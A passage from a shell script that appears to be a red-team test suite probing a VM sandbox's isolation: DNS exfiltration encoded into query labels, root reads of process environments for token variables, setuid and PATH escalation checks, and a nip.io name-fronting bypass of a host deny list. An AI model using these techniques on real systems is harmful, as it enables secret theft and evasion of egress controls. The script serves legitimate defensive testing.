    # suite proves the channel with a control query and a data-carrying query
    # under .invalid, the TLD reserved to never resolve: the payload reaches
    # only the resolver chain, never a third party.
    # shellcheck disable=SC3028  # the guest shell (bash) defines RANDOM; $$ is the POSIX fallback
    rand="${RANDOM:-$$}"
    control="$(nslookup example.com 2>&1)"
    control_rc=$?
    if [ "$control_rc" -eq 0 ]; then
        control_note="control resolved"
    else
        control_note="control did NOT resolve: $(printf '%s' "$control" | tail -n 1)"
    fi

    data_hex="$(hex "phase=$PHASE guest=$rand")"
    label="$(printf '%s' "$data_hex" | fold -w 60 | paste -sd. -)"
    query="t$rand.1.$label.invalid"
    exfil="$(nslookup "$query" 2>&1)"
    case "$exfil" in
        *NXDOMAIN* | *Non-existent* | *non-existent* | *"No answer"*)
            # A resolver that refuses every name refuses this one too: only next
            # to a control that resolved does the refusal show a query that
            # travelled the resolver chain.
            if [ "$control_rc" -eq 0 ]; then
                report PASS E01 "DNS resolves under every policy" \
                    "documented limit (SPEC.md, Known limitations): a data-carrying query to .invalid completed ($control_note); no egress list covers DNS, and no log line names a query"
                report_extra "query: $query"
            else
                cannot_tell E01 "DNS resolves under every policy" \
                    "the resolver refused the data-carrying query, and the control lookup of example.com too, which shows no channel ($control_note)"
            fi
        ;;
        *)
            report FAIL E01 "DNS resolves under every policy" \
                "the data-carrying query did not complete: $(printf '%s' "$exfil" | tail -n 1) ($control_note). DNS is down, or the documented limit closed: then SPEC.md's Known limitations and this probe change together"
        ;;
    esac

    # What label capacity the channel takes: DNS caps one label at 63 bytes.
    long_hex="$(hex "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123")"
    long_label="$(printf '%s' "$long_hex" | fold -w 60 | paste -sd. -)"
    long_out="$(nslookup "t$rand.2.$long_label.invalid" 2>&1)"
    case "$long_out" in
        *NXDOMAIN* | *Non-existent* | *non-existent* | *"No answer"*)
            report INFO E02 "DNS label capacity" "a long multi-label query completed"
        ;;
        *)
            report INFO E02 "DNS label capacity" \
                "$(printf '%s' "$long_out" | tail -n 1)"
        ;;
    esac
}

# ---------------------------------------------------------------------------
# [I] In-guest privilege escalation
# ---------------------------------------------------------------------------

section_privesc() {
    printf '\n== [I] In-guest privilege escalation ==\n'

    # The VM is the boundary, not the guest uid: becoming root inside the guest
    # is no escape. It is still a root the guest contract does not hand out
    # (SPEC.md: a uid-1000 user with no sudo and no doas), and the step before
    # any attack on the engine's agent or on a device the host serves. So a
    # probe here fails on a route to that root, and above all on the egress
    # token ([C]) in its reach. This section is the seam where host-side
    # privilege-escalation scripts are added.

    # I01 INFO: the escalation surface at a glance.
    tools=""
    has sudo && tools="sudo"
    has doas && tools="${tools:+$tools,}doas"
    [ -n "$tools" ] || tools="none"
    suid_count="$(find / -xdev \( -perm -4000 -o -perm -2000 \) -type f 2>/dev/null | wc -l | tr -d ' ')"
    if has getcap; then
        caps="$(getcap -r / 2>/dev/null | wc -l | tr -d ' ') file capability entries"
    else
        caps="getcap not installed"
    fi
    report INFO I01 "escalation surface" \
        "escalation tools: $tools; setuid/setgid files: ${suid_count:-0}; $caps"
    report_extra "pid 1: $(cmd_of 1)"
    report_extra "PATH=$PATH"

    # I02: a password-free path to root. `sudo -n` / `doas -n` exit non-zero
    # when a credential would be needed; a zero exit is root with no secret.
    root_reached=0
    if { has sudo && sudo -n true 2>/dev/null; } ||
        { has doas && doas -n true 2>/dev/null; }; then
        report FAIL I02 "passwordless root" \
            "sudo/doas reached root with no credential: the session user becomes root in the guest, where the guest contract gives it neither tool"
        root_reached=1
    else
        report PASS I02 "passwordless root" \
            "no sudo or doas offered the session user a password-free root"
    fi

    # I03: if root is a password-free hop, does it defeat the egress-token
    # isolation [C] holds for the session user? Root reading the token from the
    # engine's process environment would let an escalated guest frame flows as
    # its machine.
    if [ "$root_reached" -eq 1 ]; then
        as_root_hits="$( {
            sudo -n sh -c 'cat /proc/[0-9]*/environ' 2>/dev/null ||
                doas -n sh -c 'cat /proc/[0-9]*/environ' 2>/dev/null
        } | tr '\000' '\n' | grep -cE 'INTERCEPTOR|_TOKEN|SMOLVM_' || true)"
        if [ "${as_root_hits:-0}" -gt 0 ]; then
            report FAIL I03 "root defeats token isolation" \
                "$as_root_hits token/VMM variable(s) readable once escalated to root: in-guest escalation reaches the egress secret"
        else
            report PASS I03 "root defeats token isolation" \
                "no token or VMM variable in any process environment even as root"
        fi
    else
        report PASS I03 "root defeats token isolation" \
            "no password-free root to test the token against"
    fi

    # I04: a setuid/setgid file the session user can rewrite runs the user's own
    # code as the file's owner. A writable setuid-root binary is direct
    # escalation.
    writable_suid="$(find / -xdev \( -perm -4000 -o -perm -2000 \) -type f 2>/dev/null |
        while IFS= read -r f; do [ -w "$f" ] && printf '%s\n' "$f"; done | head -n 5)"
    if [ -n "$writable_suid" ]; then
        report FAIL I04 "writable setuid/setgid binary" \
            "a setuid/setgid file is writable by the session user: $(printf '%s' "$writable_suid" | tr '\n' ' ')"
    else
        report PASS I04 "writable setuid/setgid binary" \
            "no setuid/setgid file is writable by the session user"
    fi

    # I05: a directory the session user holds in root's PATH lets the user plant
    # a binary that a later privileged command runs. Where the directory
    # stands decides nothing: a name the system directories before it do not
    # hold, or a later change of the PATH, makes the planted file the one that
    # runs. Root's PATH comes from its login shell when root is reachable.
    # Otherwise it is the image config's PATH, which run.sh reads from the
    # archive and passes as the second argument: the suite's own PATH is the
    # session user's login PATH, and says nothing of root's.
    root_path=""
    if [ "$root_reached" -eq 1 ]; then
        root_path="$(sudo -n sh -lc 'printf %s "$PATH"' 2>/dev/null ||
            doas -n sh -lc 'printf %s "$PATH"' 2>/dev/null)"
    fi
    [ -n "$root_path" ] || root_path="$CONFIG_PATH"
    held="$(held_in "$root_path")"
    if [ -z "$root_path" ]; then
        cannot_tell I05 "writable directory in root's PATH" \
            "root's PATH could not be read: the runner read no image config, and root is out of reach"
    elif [ -n "$held" ]; then
        report FAIL I05 "writable directory in root's PATH" \
            "the session user holds a directory in root's PATH ($root_path): $held — a planted binary runs when root resolves a name"
    else
        report PASS I05 "writable directory in root's PATH" \
            "the session user holds no directory in root's PATH ($root_path)"
    fi

    # I06: what root's programs are made of, against the session user. The
    # official image hands the session user the Nix store, so that its Nix
    # installs without root, and a name in /bin that links into that store runs
    # a file of the session user's. The owner of a file rewrites it. The owner
    # of a directory replaces what it holds, whatever the file's own owner, and
    # the owner of a directory above renames that directory aside and puts its
    # own in its place. So the probe reads the file each name runs in the
    # system directories of root's PATH, the one I05 read, the directory of
    # every link on the way to that file, and every directory above each, up
    # to /. The shell is more than its binary, too: linked dynamically, it
    # loads its loader and its C library from paths of their own, so the probe
    # reads every file mapped into the suite's own shell as well. It fails on
    # any path the session user owns or can write: what that user puts there,
    # a later root process runs. A directory of that PATH whose names it could
    # not list, and an owner it could not read, leave it unable to tell. It
    # writes nothing.
    # shortcut: a program other than the shell is read as its one file, since
    # only a running process shows what it loads; read each program's own
    # loader and libraries once /bin holds a dynamically linked one.
    exe="$(readlink -f "/proc/$$/exe" 2>/dev/null)"
    shell="$(readlink -f /bin/sh 2>/dev/null)"
    if [ -z "$exe" ] || [ "$exe" != "$shell" ]; then
        cannot_tell I06 "writable system binaries" \
            "the suite runs under ${exe:-an executable it cannot read}, which is not /bin/sh (${shell:-unresolved})"
    else
        mapped="$(awk '$6 ~ /^\// { print $6 }' "/proc/$$/maps" 2>/dev/null | sort -u)"
        if [ -z "$mapped" ]; then
            cannot_tell I06 "writable system binaries" \
                "the memory map of the suite's shell, /proc/$$/maps, names no file"
        else
            programs="$(system_programs "$root_path")"
            unlisted="$(printf '%s\n' "$programs" | sed -n 's/^unlisted //p' | paste -sd ' ' -)"
            checked="$(printf '%s\n' "$mapped" "$programs" | sed '/^unlisted /d; /^$/d' | held_or_unread "$(id -u)")"
            unread="$(printf '%s\n' "$checked" | sed -n 's/^unread //p' | paste -sd ' ' -)"
            held="$(printf '%s\n' "$checked" | sed -n 's/^held //p' | paste -sd ' ' -)"
            if [ -n "$unread" ]; then
                cannot_tell I06 "writable system binaries" \
                    "the owner could not be read of what /bin/sh is made of, of what a name runs in the system directories of root's PATH ($root_path), or of a directory on the way to one: $unread"
            elif [ -n "$unlisted" ]; then
                cannot_tell I06 "writable system binaries" \
                    "the names could not be listed of a system directory of root's PATH ($root_path): $unlisted"
            elif [ -n "$held" ]; then
                report FAIL I06 "writable system binaries" \
                    "the session user owns or can write what /bin/sh is made of, what a name runs in the system directories of root's PATH ($root_path), or a directory on the way to one: $held"
            else
                report PASS I06 "writable system binaries" \
                    "the session user owns and can write none of the files /bin/sh is made of, none of the files a name runs in the system directories of root's PATH ($root_path), and no directory on the way to one"
            fi
        fi
    fi

    # I06 once more, for where the shell loads. A program linked at a fixed
    # address sits at the same place in every process, so whoever exploits a
    # memory bug in it already knows where its code is. A position-independent
    # one lets the kernel pick the place at each start. The type field of the
    # executable's ELF (Executable and Linkable Format) header says which: 2 for
    # a fixed address, 3 for position independent. A statically linked shell is
    # fixed unless it is linked as a static PIE (position-independent
    # executable). It reads the file and writes nothing.
    case "$(od -An -tu2 -j16 -N2 "$shell" 2>/dev/null | tr -d ' ')" in
        3)
            report PASS I06 "fixed-address system binaries" \
                "$shell is position independent: the kernel is free to load /bin/sh at a different address in each process"
            ;;
        2)
            report FAIL I06 "fixed-address system binaries" \
                "$shell is linked at a fixed address: /bin/sh loads at the same place in every process"
            ;;
        *)
            cannot_tell I06 "fixed-address system binaries" \
                "the ELF type of ${shell:-/bin/sh} could not be read"
            ;;
    esac

    # I07: terminal descriptions root takes from the session user. The shell's
    # line editing reads how to drive the terminal from a description, and
    # ncurses looks for one in TERMINFO, TERMINFO_DIRS and ~/.terminfo before
    # root's /usr/share/terminfo. A root shell that inherits one of them pointing
    # at the session user's files parses what that user wrote, and a crafted
    # description is how CVE-2023-29491 attacked ncurses. The probe plants a
    # copy of xterm-256color under a name /usr/share/terminfo lacks, and points
    # TERMINFO at it. As the session user, the shell must find it: that is the
    # control. As root of a user namespace, it must not. It writes only under
    # the run's report directory.
    planted="$REPORT_DIR/terminfo"
    mkdir -p "$planted/m" &&
        cat /usr/share/terminfo/x/xterm-256color >"$planted/m/moonmchn-planted" 2>/dev/null
    if ! found_terminal "$(shell_greeting "$planted")"; then
        cannot_tell I07 "terminal descriptions root takes from the user" \
            "the session user's shell found no description of a terminal TERMINFO describes, so finding none as root would prove nothing"
    elif ! unshare -r true 2>/dev/null; then
        cannot_tell I07 "terminal descriptions root takes from the user" \
            "unshare -r could not make a user namespace to run the shell as root"
    elif found_terminal "$(shell_greeting "$planted" "unshare -r")"; then
        report FAIL I07 "terminal descriptions root takes from the user" \
            "a root shell read the terminal description TERMINFO points at, which the session user wrote"
    else
        report PASS I07 "terminal descriptions root takes from the user" \
            "a root shell ignored TERMINFO and found no description of the planted terminal; the session user's shell found it"
    fi
}

# ---------------------------------------------------------------------------
# Phase-specific probes
# ---------------------------------------------------------------------------

section_open() {
    printf '\n== [F] Default policy: allow = ["*"], deny = [] ==\n'

    # Every fresh install allows every host, until deny by default lands
    # (docs/ROADMAP.md): under that list a named fetch goes through. This is
    # the documented default, and the phase's first control.
    if has wget; then
        err="$(timeout 25 wget -q -O "$REPORT_DIR/example.html" https://example.com/ 2>&1)"
        rc=$?
        if [ "$rc" -eq 0 ]; then
            report PASS F01 "default policy is open" \
                "documented default (docs/ROADMAP.md: deny by default): the guest fetched https://example.com/ under allow = [\"*\"], the list every fresh install boots with"
        else
            report FAIL F01 "default policy is open" \
                "the fetch failed under the open policy: check DNS and the network first ($err)"
        fi
    else
        cannot_tell F01 "default policy is open" "wget not available"
    fi

    # The negative probes read silence as a held wall, so each request they send
    # must draw an answer where the policy admits it, as the open default does:
    # G02 and H02 send F02's request, and G03 sends F03's hello.
    f2="$(tcp_probe example.com 80 5)"
    case "$f2" in
        REACHED*) report PASS F02 "unnamed flow draws an answer" "example.com:80 answered ($f2)" ;;
        TOOL-MISSING*) cannot_tell F02 "unnamed flow draws an answer" "$f2" ;;
        *)
            report FAIL F02 "unnamed flow draws an answer" \
                "the open default admits unnamed flows, yet example.com:80 sent nothing: check DNS and the network first, then tcp_probe's request ($f2)"
        ;;
    esac
    if has openssl; then
        f3="$(tls_probe www.wikipedia.org 443 www.wikipedia.org)"
        case "$f3" in
            COMPLETED* | ANSWERED*)
                report PASS F03 "named flow draws an answer" "www.wikipedia.org answered a hello naming it ($f3)"
            ;;
            CUT*)
                report FAIL F03 "named flow draws an answer" \
                    "the open default admits named flows, yet the hello to www.wikipedia.org was cut: check DNS and the network first ($f3)"
            ;;
            *) cannot_tell F03 "named flow draws an answer" "neither completed nor cut: $f3" ;;
        esac
    else
        cannot_tell F03 "named flow draws an answer" \
            "openssl not installed; the redteam image (make redteam) carries it"
    fi
}

section_allowlist() {
    printf '\n== [G] Allow list: named hosts only ==\n'

    # A hostname in allow admits a named TLS flow to its address, and nothing
    # else. wget's hello carries example.com as its SNI.
    if has wget; then
        err="$(timeout 25 wget -q -O "$REPORT_DIR/allowed.html" https://example.com/ 2>&1)"
        rc=$?
        if [ "$rc" -eq 0 ]; then
            report PASS G01 "listed host over TLS" "the allow entry admitted the flow it names"
        else
            case "$err" in
                *TLS* | *https* | *"not compiled"*)
                    cannot_tell G01 "listed host over TLS" "wget lacks TLS: $err" ;;
                *)
                    report FAIL G01 "listed host over TLS" \
                        "the allow entry did NOT admit its own host: check DNS and the network first, then the decider ($err)"
                ;;
            esac
        fi
    else
        cannot_tell G01 "listed host over TLS" "wget not available"
    fi

    # An unnamed flow — plain bytes, no TLS hello — cannot be checked against
    # a hostname: a list without an IP literal and without a bare * must turn
    # it away (SPEC.md: plain HTTP carries no name).
    u1="$(tcp_probe example.com 80 5)"
    case "$u1" in
        REACHED*)
            report FAIL G02 "unnamed flow to listed host" \
                "a nameless flow reached the listed host's address ($u1): a hostname in allow admitted an unnamed flow"
        ;;
        TOOL-MISSING*) cannot_tell G02 "unnamed flow to listed host" "$u1" ;;
        UNSENT*) cannot_tell G02 "unnamed flow to listed host" "the dial never left the guest: $u1" ;;
        *)
            report PASS G02 "unnamed flow to listed host" \
                "denied ($u1): a hostname in allow admits only named flows"
        ;;
    esac

    # A host the list does not name, named truthfully in a TLS hello. G02 shows
    # unnamed flows denied; this is the check on the names themselves, which a
    # list admitting every named flow would fail.
    if has openssl; then
        u2="$(tls_probe www.wikipedia.org 443 www.wikipedia.org)"
        case "$u2" in
            COMPLETED* | ANSWERED*)
                report FAIL G03 "unlisted host" \
                    "www.wikipedia.org answered a hello naming it under a list that does not name it ($u2)"
            ;;
            CUT*) report PASS G03 "unlisted host" "the hello naming an unlisted host was cut: $u2" ;;
            *) cannot_tell G03 "unlisted host" "neither completed nor cut: $u2" ;;
        esac
    else
        cannot_tell G03 "unlisted host" "openssl not installed; the redteam image (make redteam) carries it"
    fi
}

section_denylist() {
    printf '\n== [H] Deny list: example.com denied under allow = ["*"] ==\n'

    # A denied name, named truthfully in a TLS hello, is denied. The gateway
    # resets a denied flow's hello before the denied host answers it, however
    # long the verdict took, and the wall holding reads as a handshake cut
    # with zero bytes read; a certificate from the denied host, or application
    # data after it, is the wall broken. (Until 2026-11-28 this probe read as
    # a completed handshake the "Verify return code: 0 (ok)" that OpenSSL 3.5
    # prints even for a handshake that read zero bytes, and FAILed on every
    # run; the corrected `tls_probe` classifies on the certificate received.)
    if has openssl; then
        t1="$(tls_probe example.com 443 example.com)"
        case "$t1" in
            COMPLETED*)
                # The denied host's certificate reached the guest; probe how
                # far the flow went.
                data="$( (printf 'GET / HTTP/1.0\r\nHost: example.com\r\n\r\n'; sleep 3) \
                    | timeout 12 openssl s_client -connect example.com:443 -servername example.com -quiet 2>&1 \
                    | head -c 200)"
                case "$data" in
                    *HTTP/1.* | *"<!doctype"* | *"<!DOCTYPE"* | *"<html"*)
                        report FAIL H01 "denied host named truthfully" \
                            "application data was exchanged with the denied host: the deny never took effect ($t1)"
                    ;;
                    *)
                        report FAIL H01 "denied host named truthfully" \
                            "the denied host completed its TLS handshake with the guest — its certificate reached the guest through the wall, though the first application-data write was reset ($t1)"
                    ;;
                esac
            ;;
            ANSWERED*)
                report FAIL H01 "denied host named truthfully" \
                    "the denied host answered the guest through the wall before the flow was cut ($t1)"
            ;;
            CUT*)
                report PASS H01 "denied host named truthfully" \
                    "the TLS handshake to the denied name was cut: $t1"
            ;;
            *)
                cannot_tell H01 "denied host named truthfully" "neither completed nor cut: $t1"
            ;;
        esac
    else
        cannot_tell H01 "denied host named truthfully" \
            "openssl not installed; the redteam image (make redteam) carries it"
    fi

    # An unnamed flow under a bare * with one hostname in deny is denied: the
    # decider has no name to check against the entry (SPEC.md: one hostname in
    # deny turns away every protocol that sends no TLS hello first).
    p="$(tcp_probe example.com 80 5)"
    case "$p" in
        REACHED*)
            report FAIL H02 "unnamed flow to denied host" \
                "a nameless flow reached the denied host's address ($p): one hostname in deny must turn every flow without a name away"
        ;;
        TOOL-MISSING*) cannot_tell H02 "unnamed flow to denied host" "$p" ;;
        UNSENT*) cannot_tell H02 "unnamed flow to denied host" "the dial never left the guest: $p" ;;
        *)
            report PASS H02 "unnamed flow to denied host" \
                "denied ($p): a hostname in deny turns unnamed flows away, as designed"
        ;;
    esac

    # The documented limit against a hostile guest: a denied server's address,
    # named under a name of the guest's own choosing — a wildcard DNS service
    # such as nip.io. The chosen name resolves to the dialed address, so it
    # binds; it is not the denied name, so deny does not match. The probe pins
    # that limit. No third party is involved beyond the DNS and TCP an ordinary
    # lookup makes.
    if has openssl; then
        # busybox nslookup prints answers as "Address 1: 93.184.216.34", and
        # its server block as "Address: 100.96.0.1:53": an IPv4-shaped field
        # alone tells the two apart.
        ip="$(nslookup example.com 2>/dev/null \
            | awk '/^Address/ { for (i = 1; i <= NF; i++) if ($i ~ /^([0-9]{1,3}\.){3}[0-9]{1,3}$/) print $i }' \
            | tail -n 1)"
        if [ -n "$ip" ]; then
            front="$(printf '%s' "$ip" | tr '.' '-').nip.io"
            t3="$(tls_probe "$ip" 443 "$front")"
            case "$t3" in
                COMPLETED* | ANSWERED*)
                    # The denied server's address answered the chosen name's
                    # flow — its certificate, or any bytes: the wall let the
                    # flow through under a name of the guest's own choosing.
                    report PASS H03 "chosen name reaches a denied address" \
                        "documented limit (SPEC.md, Known limitations): the denied server's address answered under $front ($t3); a hostname in deny stops only a guest that names its target truthfully"
                ;;
                CUT*)
                    report FAIL H03 "chosen name reaches a denied address" \
                        "the chosen-name flow was cut: $t3. The name did not bind, which the daemon's log tells, or the documented limit closed: then SPEC.md's Known limitations and this probe change together"
                ;;
                *)
                    cannot_tell H03 "chosen name reaches a denied address" "neither completed nor cut: $t3"
                ;;
            esac
        else
            cannot_tell H03 "chosen name reaches a denied address" "example.com's address did not resolve for the demo"
        fi
    else
        cannot_tell H03 "chosen name reaches a denied address" "openssl not installed"
    fi
}

# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

main() {
    missing=""
    for tool in $TOOLS; do
        has "$tool" || missing="$missing $tool"
    done
    if [ -n "$missing" ]; then
        printf 'setup error: the image lacks:%s\n' "$missing"
        exit 2
    fi

    mkdir -p "$REPORT_DIR"

    printf '== %s — phase: %s ==\n' "$SUITE" "$PHASE"
    printf 'started %s as %s\n' "$(date -u 2>/dev/null)" "$(id 2>/dev/null)"

    section_recon
    section_mounts
    section_agent_and_secrets
    section_network_walls
    section_dns_channel
    section_privesc

    case "$PHASE" in
        open) section_open ;;
        allowlist) section_allowlist ;;
        denylist) section_denylist ;;
        *)
            printf 'unknown phase: %s (open, allowlist, denylist)\n' "$PHASE"
            exit 2
            ;;
    esac

    printf '\n== Summary ==\n'
    printf 'passed=%s failed=%s\n' "$PASS" "$FAIL"
    [ -z "$FAILED" ] || printf 'failed:%s\n' "$FAILED"

    [ "$FAIL" -eq 0 ]
}

main
